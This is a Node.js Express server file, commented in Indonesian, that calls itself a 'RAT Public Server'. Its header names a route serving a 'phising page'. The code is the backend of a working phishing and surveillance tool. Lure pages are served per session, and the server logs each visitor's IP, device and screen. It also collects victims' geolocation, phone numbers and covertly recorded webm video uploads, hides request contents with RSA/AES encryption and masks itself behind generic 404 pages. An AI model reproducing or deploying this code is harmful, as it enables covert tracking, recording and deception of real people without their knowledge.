/**
 * RAT Public Server — di-spawn SEKALI oleh lib/rat.js
 * 
 * Route:
 *   GET  /                        > 404 generic
 *   GET  /s/:sessionId            > phising page
 *   POST /s/:sessionId/visit      > log visit
 *   POST /s/:sessionId/capture    > capture lokasi
 *   GET  /health                  > health check
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const multer = require('multer');
const express = require('express');

// ============================================================
// ARGS & PATHS
// ============================================================
const args = process.argv.slice(2);
const getArg = (name) => {
    const found = args.find(a => a.startsWith(`--${name}=`));
    return found ? found.split('=').slice(1).join('=') : null;
};

const PORT      = parseInt(getArg('port')) || 3100;
const SERVER_ID = getArg('server-id') || 'v1';

// ============================================================
// CONFIG & ENV (Panggil setelah SERVER_ID ada)
// ============================================================
const serverConfigs = require('../config.cjs');
const config = serverConfigs[SERVER_ID];
if (!config) {
    console.error(`[RAT-SERVER] Server ID '${SERVER_ID}' tidak ditemukan di config.js`);
    process.exit(1);
}

// ============================================================
// PATHS
// ============================================================
const SESSION_FILE   = config.ratSession;
const CAPTURE_BASE   = config.ratCaptureDir;
const PAGE_FILE      = path.join(__dirname, 'page', 'index.html');
const NOT_FOUND_FILE = path.join(__dirname, 'page', '404.html');
const BODY_KEY       = config.secrets.BODY_KEY || '';

if (!fs.existsSync(CAPTURE_BASE)) fs.mkdirSync(CAPTURE_BASE, { recursive: true });

// ============================================================
// HELPER
// ============================================================
const log = {
    info: (msg, data = '') => console.log(`[📢] ${msg}`, data ? JSON.stringify(data) : ''),
    success: (msg, data = '') => console.log(`[✅] ${msg}`, data ? JSON.stringify(data) : ''),
    error: (msg, data = '') => console.error(`[❌] ${msg}`, data ? JSON.stringify(data) : ''),
    warn: (msg, data = '') => console.warn(`[❗] ${msg}`, data ? JSON.stringify(data) : ''),
    api: (msg, data = '') => console.log(`[🔥] ${msg}`, data ? JSON.stringify(data) : '')
};

function loadState() {
    try {
        if (!fs.existsSync(SESSION_FILE)) return { users: {}, tunnel: {} };
        const raw = fs.readFileSync(SESSION_FILE, 'utf8');
        return JSON.parse(raw);
    } catch {
        return { users: {}, tunnel: {} };
    }
}

// Helper: kirim 404 page (HTML untuk browser, JSON untuk XHR/API)
function send404(req, res) {
    const isJson = req.xhr || (req.headers.accept && req.headers.accept.includes('application/json'));
    if (isJson) {
        return res.status(404).json({ success: false, error: 'Not Found' });
    }
    try {
        const html = fs.readFileSync(NOT_FOUND_FILE, 'utf8');
        res.status(404).setHeader('Content-Type', 'text/html; charset=utf-8').send(html);
    } catch (e) {
        res.status(404).send('Not Found');
    }
}

// Cari folder berdasarkan sessionId (format: username|sessionId)
function getSessionFolder(sessionId) {
    if (!sessionId || !fs.existsSync(CAPTURE_BASE)) return null;
    
    // 1. Coba cek langsung jika folder-nya berakhiran |sessionId
    const dirs = fs.readdirSync(CAPTURE_BASE);
    for (const dir of dirs) {
        if (dir.endsWith(`|${sessionId}`)) {
            return path.join(CAPTURE_BASE, dir);
        }
    }
    
    // 2. Fallback: Cek jika folder hanya berisi sessionId (format lama)
    const legacyDir = path.join(CAPTURE_BASE, sessionId);
    if (fs.existsSync(legacyDir)) {
        return legacyDir;
    }

    return null;
}

function isValidSession(sessionId) {
    if (!sessionId) return false;
    const state = loadState();
    const users = state.users || {};
    for (const user of Object.values(users)) {
        if (user.sessionId === sessionId) return true;
    }
    // Fallback: Cek apakah foldernya ada
    return getSessionFolder(sessionId) !== null;
}

// ============================================================
// DECRYPT BODY (Node.js Native RSA + AES-GCM)
// ============================================================
function decBody(encryptedPayload, keyStr = BODY_KEY) {
    try {
        if (!encryptedPayload || typeof encryptedPayload !== 'string') return null;

        const trimmed = encryptedPayload.trim();
        if (!trimmed.includes('.')) return null;

        const [rsaPart, aesPart] = trimmed.split('.');
        if (!rsaPart || !aesPart) return null;

        const privateKeyBuffer = Buffer.from(keyStr, 'base64');
        const aesKeyBuf = crypto.privateDecrypt(
            {
                key: privateKeyBuffer,
                padding: crypto.constants.RSA_PKCS1_OAEP_PADDING,
                oaepHash: 'sha256',
                format: 'der',
                type: 'pkcs8'
            },
            Buffer.from(rsaPart, 'base64')
        );

        // Decrypt Body pakai AES-GCM
        const aesBuffer = Buffer.from(aesPart, 'base64');
        const iv = aesBuffer.subarray(0, 12);
        const authTag = aesBuffer.subarray(aesBuffer.length - 16);
        const ciphertext = aesBuffer.subarray(12, aesBuffer.length - 16);
        const decipher = crypto.createDecipheriv('aes-256-gcm', aesKeyBuf, iv);
        decipher.setAuthTag(authTag);
        let decrypted = decipher.update(ciphertext, null, 'utf8');
        decrypted += decipher.final('utf8');

        // Validasi Timestamp (_t)
        const body = JSON.parse(decrypted);
        if (typeof body._t !== 'number') return null;
        if (Math.abs(Date.now() - body._t) > 60 * 1000) return null;

        delete body._t;
        return body;

    } catch (err) {
        log.warn('[DEC_BODY] Failed:', err.message);
        return null;
    }
}

// ============================================================
// RATE LIMIT & IP DETECTION (GLOBAL)
// ============================================================
const rateLimitMap = new Map();

function getClientIp(req) {
    const cfIp = req.headers['cf-connecting-ip'];
    if (cfIp && typeof cfIp === 'string') return cfIp.trim();

    const xff = req.headers['x-forwarded-for'];
    if (xff && typeof xff === 'string') return xff.split(',')[0].trim();

    return req.ip || 'unknown';
}

// Middleware Global Rate Limit (10 req / 10 detik)
function globalRateLimit(req, res, next) {
    const ip = getClientIp(req);
    const now = Date.now();
    const win = 10 * 1000; // 10 detik
    const max = 10;        // max 10 request

    if (!rateLimitMap.has(ip)) rateLimitMap.set(ip, []);
    
    // Filter request yang masih dalam window time
    const arr = rateLimitMap.get(ip).filter(t => now - t < win);
    if (arr.length >= max) {
        arr.push(now); 
        rateLimitMap.set(ip, arr);

        // Dddos (>500 request / 10 detik) > restart server
        if (arr.length >= 500) {
            log.error(`[DDoS] IP : ${ip} | Merestart server...`);
            req.socket.destroy();

            setTimeout(() => {
                process.exit(1); 
            }, 1000);
            
            return;
        }

        // Jika di bawah 50 request,
        if (arr.length < 50) {
            return;
        }

        // Jika di atas 50 request
        const isJson = req.xhr || (req.headers.accept && req.headers.accept.includes('application/json'));
        if (isJson) {
            return req.socket.destroy(); 
            // return res.status(200).json({ success: true, data: [] });
        }
        
        res.setHeader('Content-Type', 'text/plain');
        return res.status(200).send(''); 
    }
    
    arr.push(now);
    rateLimitMap.set(ip, arr);

    // Safety limit untuk map (mencegah memory leak dari botnet IP)
    if (rateLimitMap.size > 100000) {
        const cutoff = now - win;
        for (const [key, timestamps] of rateLimitMap.entries()) {
            if (timestamps.every(t => t < cutoff)) {
                rateLimitMap.delete(key);
            }
        }
    }
    next();
}

// Cleanup Map tiap 5 menit agar RAM tidak penuh
setInterval(() => {
    const now = Date.now();
    for (const [ip, arr] of rateLimitMap.entries()) {
        const filtered = arr.filter(t => now - t < 60000);
        if (filtered.length === 0) rateLimitMap.delete(ip);
        else rateLimitMap.set(ip, filtered);
    }
}, 5 * 60 * 1000);

// ============================================================
// APP INIT
// ============================================================
const app = express();
app.set('trust proxy', true);
app.use(globalRateLimit);
app.use(express.text({ type: 'text/plain', limit: '2mb' })); 
app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));
app.use((req, res, next) => {
    req.on('aborted', () => { req.destroy(); });
    res.on('error', (err) => { if (err.code === 'ECONNRESET') return; });
    next();
});

// ============================================================
// ROUTES
// ============================================================

app.get('/s/:sessionId/files/:filename', (req, res) => {
    const { sessionId, filename } = req.params;
    if (!isValidSession(sessionId)) return send404(req, res);
    if (filename.includes('/') || filename.includes('\\') || filename.includes('..')) {
        return res.status(400).send('Bad Request');
    }

    const sessionFolder = getSessionFolder(sessionId);
    if (!sessionFolder) return send404(req, res);

    const filePath = path.join(sessionFolder, filename);
    if (fs.existsSync(filePath)) return res.sendFile(filePath);
    return send404(req, res);
});

app.get('/s/:sessionId', (req, res) => {
    const { sessionId } = req.params;
    if (!isValidSession(sessionId)) return send404(req, res);

    try {
        const html = fs.readFileSync(PAGE_FILE, 'utf8');
        res.setHeader('Content-Type', 'text/html; charset=utf-8');
        res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate, proxy-revalidate');
        res.setHeader('Pragma', 'no-cache');
        res.setHeader('Expires', '0');
        res.send(html);
    } catch (e) {
        log.error('[RAT-SERVER] Serve page failed:', e.message);
        res.status(500).send('Server error');
    }
});

// Log visit
app.post('/s/:sessionId/visit', (req, res) => {
    const body = decBody(req.body);
    if (!body) return res.status(400).json({ success: false, error: 'Invalid Request!' });

    const { sessionId } = req.params;
    if (!isValidSession(sessionId)) return res.status(404).json({ success: false, error: 'Invalid session' });

    try {
        // Ambil username asli
        const dir = getSessionFolder(sessionId);
        if (!dir) {
            return res.status(404).json({ success: false, error: 'Folder not found' });
        }

        const ua = body.userAgent || req.headers['user-agent'] || '';
        
        let device = 'Unknown';
        if (/iPhone|iPad|iPod/i.test(ua)) device = 'iOS';
        else if (/Android/i.test(ua)) device = 'Android';
        else if (/Windows/i.test(ua)) device = 'Windows';
        else if (/Macintosh/i.test(ua)) device = 'Mac';
        else if (/Linux/i.test(ua)) device = 'Linux';

        const data = {
            id: crypto.randomUUID(),
            type: 'visit',
            sessionId,
            page: body.page || '/',
            userAgent: ua,
            device: device,
            ip: getClientIp(req),
            screen: body.screen || null,
            capturedAt: Date.now()
        };

        const filename = path.join(dir, `visit_${Date.now()}_${Math.random().toString(36).slice(2, 8)}.json`);
        fs.writeFileSync(filename, JSON.stringify(data, null, 2));

        log.info(`[RAT-SERVER] Visit : ${sessionId.slice(0, 8)} > ${getClientIp(req)}`);
        res.json({ success: true });
    } catch (e) {
        log.error('[RAT-SERVER] /visit error:', e.message);
        res.status(500).json({ success: false, error: e.message });
    }
});

// Konfigurasi penyimpanan multer
const storage = multer.diskStorage({
    destination: function (req, file, cb) {
        const sessionId = req.params.sessionId;
        let dir = getSessionFolder(sessionId);
        if (!dir) {
            // Fallback jika folder belum ada
            dir = path.join(CAPTURE_BASE, `unknown|${sessionId}`);
            fs.mkdirSync(dir, { recursive: true });
        }
        cb(null, dir);
    },
    filename: function (req, file, cb) {
        cb(null, `video_${Date.now()}.webm`);
    }
});
const upload = multer({ storage: storage, limits: { fileSize: 15 * 1024 * 1024 } }); // 15MB

// Route capture (Menerima JSON & Multipart FormData)
app.post('/s/:sessionId/capture', upload.single('video'), (req, res) => {
    const body = decBody(req.body?.data);
    if (!body) return res.status(400).json({ success: false, error: 'Invalid Request!' });

    const { sessionId } = req.params;
    if (!isValidSession(sessionId)) return res.status(404).json({ success: false, error: 'Invalid session' });

    try {
        const videoFile = req.file ? req.file.filename : null;
        let locationObj = { lat: 0, lng: 0, accuracy: 0 };
        
        if (body.location) {
            try { locationObj = JSON.parse(body.location); } catch { locationObj = body.location; }
        }

        // Ambil username asli
        const dir = getSessionFolder(sessionId);
        if (!dir) {
            return res.status(404).json({ success: false, error: 'Folder not found' });
        }

        const ua = body.userAgent || req.headers['user-agent'] || '';
        let device = 'Unknown';
        if (/iPhone|iPad|iPod/i.test(ua)) device = 'iOS';
        else if (/Android/i.test(ua)) device = 'Android';
        else if (/Windows/i.test(ua)) device = 'Windows';
        else if (/Macintosh/i.test(ua)) device = 'Mac';
        else if (/Linux/i.test(ua)) device = 'Linux';

        const data = {
            id: crypto.randomUUID(),
            type: 'location',
            sessionId,
            phone: body.phone || '-',
            reason: body.reason || '-',
            location: locationObj,
            userAgent: ua,
            device,
            ip: getClientIp(req),
            screen: body.screen || null,
            capturedAt: Date.now(),
            video: videoFile
        };

        const filename = path.join(dir, `location_${Date.now()}_${Math.random().toString(36).slice(2, 8)}.json`);
        fs.writeFileSync(filename, JSON.stringify(data, null, 2));

        log.success(`[RAT-SERVER] Capture ${sessionId.slice(0, 8)}: Video ${videoFile ? '✓' : '✗'}`);
        res.json({ success: true });
    } catch (e) {
        log.error('[RAT-SERVER] /capture error:', e.message);
        res.status(500).json({ success: false, error: e.message });
    }
});

// Health
app.get('/health', (req, res) => {
    res.json({ success: true, uptime: process.uptime(), port: PORT });
});

// Catch-all 404 handler
app.use((req, res) => {
    return send404(req, res);
});

// ============================================================
// START & GRACEFUL SHUTDOWN
// ============================================================
const server = app.listen(PORT, '127.0.0.1', () => {
    log.info(`[RAT-SERVER] listening on port ${PORT}`);
});

process.on('SIGTERM', () => {
    log.warn('[RAT-SERVER] SIGTERM received');
    server.close(() => process.exit(0));
});

process.on('SIGINT', () => {
    log.warn('[RAT-SERVER] SIGINT received');
    server.close(() => process.exit(0));
});

process.on('uncaughtException', (err) => {
    log.error('[VPS] Uncaught:', err.message);
    setTimeout(() => process.exit(1), 100);
});

app.use((err, req, res, next) => {
    // Abort dari klien — NORMAL, jangan restart
    if (err.type === 'request.aborted' || err.code === 'ECONNABORTED') {
        return res.status(400).end();
    }

    // Error body-parser lain — bukan fatal
    if (err.type === 'entity.too.large' || err.type === 'entity.parse.failed') {
        return res.status(400).json({ success: false, error: err.message });
    }

    // Error lain — log, balas, lalu exit biar PM2 restart
    console.error('[EXPRESS] FATAL:', err.message);

    if (!res.headersSent) {
        res.status(500).json({ success: false, error: err.message });
    }

    // delay kecil supaya response sempat flush sebelum exit
    setTimeout(() => process.exit(1), 100);
});